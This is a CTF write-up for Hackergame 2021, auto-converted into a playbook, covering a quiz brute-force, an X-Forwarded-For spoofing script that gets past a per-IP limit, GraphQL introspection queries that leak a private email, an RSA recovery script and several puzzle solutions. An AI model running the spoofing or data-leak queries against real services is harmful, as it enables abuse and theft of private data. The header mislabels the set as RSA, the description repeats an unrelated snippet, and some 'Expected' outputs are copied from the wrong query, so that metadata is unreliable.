# Hackergame2021 writeup by Kobe972

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7A498207410F818E`
> Repository: USTC-Hackergame/hackergame2021-writeups
> Original path: players/xuyichang/readme.md
> Source: https://github.com/USTC-Hackergame/hackergame2021-writeups/blob/080dd9779d857ac1f1483688c8b1892b038f6da2/players/xuyichang/readme.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** Unknown
**Difficulty:** 

## Description

在界面点Next或Prevoius，可以看到浏览器URL多了查询参数?page=xxx，其中xxx为点击Next的次数。直接改变浏览器中的查询参数，当调到1635000000时正好显示比赛时间。

## Concept

在界面点Next或Prevoius，可以看到浏览器URL多了查询参数?page=xxx，其中xxx为点击Next的次数。直接改变浏览器中的查询参数，当调到1635000000时正好显示比赛时间。

## Objective

Reproduce the documented solution for Hackergame2021 writeup by Kobe972 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 猫咪问答Pro Max
- 透明的文件
- FLAG助力大红包
- 图之上的信息

## Tools

python, pycryptodome

## Phases

### analysis: 猫咪问答Pro Max

第一问，看看之前的信息安全俱乐部也没有留下什么痕迹，可以从早些年举办的HackerGame入手。首先在UstcLug的Wiki https://lug.ustc.edu.cn/wiki/ 上找到信息安全大赛，可以看到有早年的比赛链接。点进去发现正好是SEC@USTC的网站，点击首页，到https://web.archive.org/web/20181003202552/http://sec.ustc.edu.cn/doku.php/start ，即可看到信息安全俱乐部社团章程，时间为2015年5月4日。 第二问，在lug官网上可以看到有4次，但是最后答案不对，于是进行爆破，得到结果为5次，最后一次是2021年的。 第三问，直接去图书馆看了，，答案是Development Team of Library，预期解法可以在官方wp上找到。 第四问，谷歌上搜SIGBOVIK 2021，并下载这一年的杂志，找到有关Newcomb-Benford的文章，可以看到使用了13个数据集。 第五问，搜Protocol Police，得知这其实是一个恶作剧，查看文档知道举报地址是/dev/null（这是一个

```python
import requests
session=requests.Session()
session.get('http://{target_ip}:10001/?token=<REDACTED_SECRET>')
data={
    'q1':'20150504',
    'q3':'Development Team of Library',
    'q5':'/dev/null'
    }
for q2 in range(0,6):
    for q4 in range(1,30):
        data['q2']=str(q2)
        data['q4']=str(q4)
        if('没有全部' not in session.post('http://{target_ip}:10001/',data=data).text):
            print('Captured!')
            print(q2)
            print(q4)
```

### analysis: 透明的文件

仔细读题，搜索“终端 五颜六色”，可以发现文件是ANSI转义序列。win10的cmd可能不支持运行，需要到github上下载ansi相关插件（如ansicon）。除此之外，可以发现下载的文件少了^[转义序列，需要补上。注意cmd里^[的打法是ctrl+[，而不是直接打这两个字符。为方便起见，编写.cpp文件进行转义字符的输出，再用ansicon打开。 <REDACTED_FLAG>

```cpp
#include
using namespace std;
int main()
{
	cout << "\033[0;0H\033[20;58H\033[8;34H\033[13;27H\033[4;2H\033[38;2;1;204;177m0\033[39m\033[14;10H\033[20;51H\033[23;"; //后面的省去了
	return 0;
 }
```

### flag_recovery: FLAG助力大红包

首先，点两次助力会提示重复的/8地址，说明IP需要前三位不同。一开始试着修改post表单的IP，发现会因为前后端IP不同被检测出。然后用Burpsuite插件伪造IP地址，虽然没成功，但是发现每次后端IP会变成随机一个数。用Wireshark抓包并搜索检测出的后端IP，发现在一个x-forwarded-for的键里面（插件也修改了这个键，但是不知道为什么burpsuite发送数据包前又自己修改了一遍）。于是本题的解决办法是使用python发送包含伪造IP的post请求包给服务器。解题脚本：

```python
import requests
import time

def start(url):
    for i in range(0,256):
        ip=str(i)+'.114.5.14'
        headers={
            'Host':'{target_ip}:10888',
            'X-Forwarded-For':ip,
            'Origin':'http://{target_ip}:10888',
        }
        data={
            'ip':ip
        }
        if '成功' not in requests.post(url,headers=headers,data=data).text:
            print(ip,'失败')
        time.sleep(1)
start('http://{target_ip}:10888/invite/bc78d4f2-a3bd-45ca-ae6e-03c04d4f14be')
```

### analysis: 图之上的信息

本题考查的是GraphQL容易泄露敏感信息的漏洞，在谷歌搜“GrapgQL vulnerability”后得知GraphQL存在信息泄露漏洞，百度搜“GraphQL 信息泄露”大概知道怎么获取敏感信息了。 具体策略： 第一步，搜索可查询参数。 第二步，查询管理员的id（不允许通过username直接查询privateEmail） 第三步，查询邮箱

Documented artifact:
http://{target_ip}:15001/graphql?query={__schema{types{name,<REDACTED_FLAG>}}}

**Expected:** {"data":{"__schema":{"types":[{"name":"Query","fields":[{"name":"note"},{"name":"notes"},{"name":"user"}]},{"name":"GNote","fields":[{"name":"id"},{"name":"contents"}]},{"name":"Int","fields":null},{"name":"String","fields":null},{"name":"GUser","fields":[{"name":"id"},{"name":"username"},{"name":"privateEmail"}]},{"name":"Boolean","fields":null},{"name":"__Schema","fields":[{"name":"description"},{"name":"types"},{"name":"queryType"},{"name":"mutationType"},{"name":"subscriptionType"},{"name":"directives"}]},{"name":"__Type","fields":[{"name":"kind"},{"name":"name"},{"name":"description"},{"name":"specifiedByUrl"},{"name":"fields"},{"name":"interfaces"},{"name":"possibleTypes"},{"name":"enumValues"},{"name":"inputFields"},{"name":"ofType"}]},{"name":"__TypeKind","fields":null},{"name":"__Field","fields":[{"name":"name"},{"name":"description"},{"name":"args"},{"name":"type"},{"name":"isDeprecated"},{"name":"deprecationReason"}]},{"name":"__InputValue","fields":[{"name":"name"},{"name":

### analysis: 图之上的信息 (command 2)

本题考查的是GraphQL容易泄露敏感信息的漏洞，在谷歌搜“GrapgQL vulnerability”后得知GraphQL存在信息泄露漏洞，百度搜“GraphQL 信息泄露”大概知道怎么获取敏感信息了。 具体策略： 第一步，搜索可查询参数。 第二步，查询管理员的id（不允许通过username直接查询privateEmail） 第三步，查询邮箱

Documented artifact:
http://{target_ip}:15001/graphql?query={user(id:1){name}}

**Expected:** {"data":{"__schema":{"types":[{"name":"Query","fields":[{"name":"note"},{"name":"notes"},{"name":"user"}]},{"name":"GNote","fields":[{"name":"id"},{"name":"contents"}]},{"name":"Int","fields":null},{"name":"String","fields":null},{"name":"GUser","fields":[{"name":"id"},{"name":"username"},{"name":"privateEmail"}]},{"name":"Boolean","fields":null},{"name":"__Schema","fields":[{"name":"description"},{"name":"types"},{"name":"queryType"},{"name":"mutationType"},{"name":"subscriptionType"},{"name":"directives"}]},{"name":"__Type","fields":[{"name":"kind"},{"name":"name"},{"name":"description"},{"name":"specifiedByUrl"},{"name":"fields"},{"name":"interfaces"},{"name":"possibleTypes"},{"name":"enumValues"},{"name":"inputFields"},{"name":"ofType"}]},{"name":"__TypeKind","fields":null},{"name":"__Field","fields":[{"name":"name"},{"name":"description"},{"name":"args"},{"name":"type"},{"name":"isDeprecated"},{"name":"deprecationReason"}]},{"name":"__InputValue","fields":[{"name":"name"},{"name":

### analysis: 图之上的信息 (command 3)

本题考查的是GraphQL容易泄露敏感信息的漏洞，在谷歌搜“GrapgQL vulnerability”后得知GraphQL存在信息泄露漏洞，百度搜“GraphQL 信息泄露”大概知道怎么获取敏感信息了。 具体策略： 第一步，搜索可查询参数。 第二步，查询管理员的id（不允许通过username直接查询privateEmail） 第三步，查询邮箱

Documented artifact:
http://{target_ip}:15001/graphql?query={user(id:1){privateEmail}}

**Expected:** {"data":{"__schema":{"types":[{"name":"Query","fields":[{"name":"note"},{"name":"notes"},{"name":"user"}]},{"name":"GNote","fields":[{"name":"id"},{"name":"contents"}]},{"name":"Int","fields":null},{"name":"String","fields":null},{"name":"GUser","fields":[{"name":"id"},{"name":"username"},{"name":"privateEmail"}]},{"name":"Boolean","fields":null},{"name":"__Schema","fields":[{"name":"description"},{"name":"types"},{"name":"queryType"},{"name":"mutationType"},{"name":"subscriptionType"},{"name":"directives"}]},{"name":"__Type","fields":[{"name":"kind"},{"name":"name"},{"name":"description"},{"name":"specifiedByUrl"},{"name":"fields"},{"name":"interfaces"},{"name":"possibleTypes"},{"name":"enumValues"},{"name":"inputFields"},{"name":"ofType"}]},{"name":"__TypeKind","fields":null},{"name":"__Field","fields":[{"name":"name"},{"name":"description"},{"name":"args"},{"name":"type"},{"name":"isDeprecated"},{"name":"deprecationReason"}]},{"name":"__InputValue","fields":[{"name":"name"},{"name":

### analysis: Easy RSA

本题关键点是获取p以及逆向获取q，根据源代码提示，要利用生成p的x和y相差较小的性质。进行如下推导： 解题脚本：

```python
import math
import sympy
from Crypto.Util.number import *

e = 65537

def get_p():
    x = 11124440021748127159092076861405454814981575144744508857178576572929321435002942998531420985771090167262256877805902135304112271641074498386662361391760451
    y = 11124440021748127159092076861405454814981575144744508857178576572929321435002942998531420985771090167262256877805902135304112271641074498386662361391661439
    value_p = sympy.nextprime(pow(math.factorial(x-y-1),x-2,x))
    return value_p

def get_q():
    value = [0,0,0,0,0,0,0,0,0,0]
    value[-1] = 80096058210213458444437404275177554701604739094679033012396452382975889905967
    for i in [8,7,6,5,4,3,2,1,0]:
        value[i]=sympy.prevprime(value[i + 1])
    phi=1
    for i in range(0,10):
        phi*=value[i]-1
    d=inverse(e,phi)%phi
    n = 1
    for i in range(10):
        n = n * value[i]
    value_q=5591130088089053683141520294620171646179623062803708281023766040254675625012293743465254007970358536660934858789388093688621793201658889399155357407224541324547522479617669812322262372851929223461622559971534394847970366311206823328200747893961649255426063204482192349202005330622561575868946656570678176047822163692259375233925446556338917358118222905050574458037965803154233167594946713038301249145097770337253930655681648299249481985768272321820718607757023350742647019762122572886601905212830744868048802864679734428398229280780215896045509020793530842541217790352661324630048261329493088812057300480085895399922301827190211956061083460036781018660201163819104150988531352228650991733072010425499238731811243310625701946882701082178190402011133439065106720309788819
    q = pow(value_q,d,n)
    return sympy.nextprime(q)

p=get_p()
q = get_q()

c = 110644875422336073350488613774418819991169603750711465190260581119043921549811353108399064284589038384540018965816137286856268590507418636799746759551009749004176545414118128330198437101472882906564195341277423007542422286760940374859966152871273887950174522820162832774361714668826122465471705166574184367478
d=inverse(e,(p-1)*(q-1))%((p-1)*(q-1))
m=pow(c,d,p*q)
m=m.to_bytes(28,'big')
m=str(m,encoding='utf-8')
print(m)
```

### analysis: 赛博厨房前两问

属于水题，直接贴答案：

Documented artifact:
level1:
0，0
向右 1 步
拿起 1 个物品
向下 1 步
向左 1 步
放下 1 个物品
向右 1 步
向上 1 步
拿起 1 个物品
向下 1 步
向左 1 步
放下 1 个物品

0，1
向右 1 步
拿起 1 个物品
向下 1 步
向左 1 步
放下 1 个物品
向右 2 步
向上 1 步
拿起 1 个物品
向下 1 步
向左 2 步
放下 1 个物品

1，0
向右 2 步
拿起 1 个物品
向下 1 步
向左 2 步
放下 1 个物品
向右 1 步
向上 1 步
拿起 1 个物品
向下 1 步
向左 1 步
放下 1 个物品

1，1
向右 2 步
拿起 1 个物品
向下 1 步
向左 2 步
放下 1 个物品
向右 2 步
向上 1 步
拿起 1 个物品
向下 1 步
向左 2 步
放下 1 个物品

level2:
共146个0
使用条件语句，放完为止

### analysis: MineCraft

阅读网页源码的这一部分： 再看gyflagh: <REDACTED_FLAG>

```javascript
function printcinput(){
    let content=document.getElementById('spann');
    if (cinput[0]==='M') {
	    if (pressplateList[64].status===false){
		    pressplateList[64].TurnOn_redstone_lamp();
		    pressplateList[64].status=true;
	    }
    }   
	if(cinput.length>=32){
		let tbool=gyflagh(cinput.join(''));
		if(tbool) {
			pressplateList[65].TurnOn_redstone_lamp();
			content.innerText='Congratulations!!!';
			return;
		}
		cinput.length=0;
	}
	content.innerText=cinput.join('');
}
```

### analysis: MineCraft (command 2)

阅读网页源码的这一部分： 再看gyflagh: <REDACTED_FLAG>

Documented artifact:
function gyflagh(_0x111955){const _0x50051f=_0x22517d;let _0x3b790d=_0x111955[_0x50051f(0x1a8)](_0x50051f(0x1b7));if(_0x3b790d===_0x50051f(0x1aa))return!![];return![];}

### analysis: MineCraft (command 3)

阅读网页源码的这一部分： 再看gyflagh: <REDACTED_FLAG>

```javascript
function(_0x6a2659){const _0x13519e=_0x22517d,_0x267e12=new Array(0x2),_0x11a961=new Array(0x4);let _0x1bf548='';plaintext=escape(this);for(var _0x485827=0x0;_0x485827<0x4;_0x485827++)_0x11a961[_0x485827]=Str4ToLong(_0x6a2659[_0x13519e(0x1a6)](_0x485827*0x4,(_0x485827+0x1)*0x4));for(_0x485827=0x0;_0x485827<plaintext[_0x13519e(0x1b8)];_0x485827+=0x8){_0x267e12[0x0]=Str4ToLong(plaintext['slice'](_0x485827,_0x485827+0x4)),_0x267e12[0x1]=Str4ToLong(plaintext[_0x13519e(0x1a6)](_0x485827+0x4,_0x485827+0x8)),code(_0x267e12,_0x11a961),_0x1bf548+=LongToBase16(_0x267e12[0x0])+LongToBase16(_0x267e12[0x1]);}return _0x1bf548;}
```

### analysis: p😭q

将下载的gif转回numpy，并将题目的各个过程逆着走一遍即可。 <REDACTED_FLAG>

```python
import numpy as np
from PIL import Image, ImageSequence
import librosa 

img = Image.open('flag.gif')
frames = np.array([np.array(frame.copy().convert('RGB').getdata(),dtype=np.uint8).reshape(frame.size[1],frame.size[0],3) for frame in ImageSequence.Iterator(img)]) #将每一个像素的RGB值用中括号包起来变成一个列表
frames=frames[:,1::2,1::2] #按奇偶性隔着取，略掉没有意义的白色间隔
spectrogram=np.array([(frames[i].sum(axis=0)[1::2][:,0]-frames[i].sum(axis=0)[1::2][:,1])/255*2-60 for i in range(0,frames.shape[0])])
spectrogram=librosa.db_to_power(spectrogram.transpose())
origin=librosa.feature.inverse.mel_to_audio(spectrogram) #逆变换
librosa.output.write_wav('origin.wav', origin, 22050, norm=False)
```

## Source

- Repository: `USTC-Hackergame/hackergame2021-writeups`
- Path: `players/xuyichang/readme.md`
- Commit: `080dd9779d857ac1f1483688c8b1892b038f6da2`
- URL: https://github.com/USTC-Hackergame/hackergame2021-writeups/blob/080dd9779d857ac1f1483688c8b1892b038f6da2/players/xuyichang/readme.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
